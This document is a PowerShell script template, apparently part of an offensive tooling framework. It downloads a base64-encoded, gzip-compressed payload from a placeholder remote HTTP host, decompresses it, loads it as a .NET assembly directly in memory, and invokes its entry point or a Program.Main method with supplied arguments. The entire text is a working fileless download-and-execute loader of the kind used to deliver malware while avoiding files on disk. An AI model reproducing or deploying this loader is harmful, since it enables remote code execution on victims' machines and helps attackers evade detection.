$data = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}');
$base64String = [System.Text.Encoding]::UTF8.GetString($data);
$decodedBytes = [Convert]::FromBase64String($base64String);
$inputStream = New-Object System.IO.MemoryStream(, $decodedBytes);
$gzipStream = New-Object System.IO.Compression.GzipStream($inputStream, [System.IO.Compression.CompressionMode]::Decompress);
$decompressedStream = New-Object System.IO.MemoryStream;
$gzipStream.CopyTo($decompressedStream);
$assembly = [System.Reflection.Assembly]::Load($decompressedStream.ToArray());
$string_args = [string[]]@({payload_args});
$arguments = [object[]]@(,$string_args);
try {
    $entryPoint = $assembly.EntryPoint
    if ($null -eq $entryPoint) {
        $bindingFlags = [System.Reflection.BindingFlags] "NonPublic, Static, Public"
        $type = $assembly.GetTypes() | Where-Object { $_.Name -eq 'Program' }
        $entryPoint = $type.GetMethod("Main", $bindingFlags)
    }
    $entryPoint.Invoke($null, $arguments)
}
catch {
    Write-Error "Failed to execute assembly: $_"
}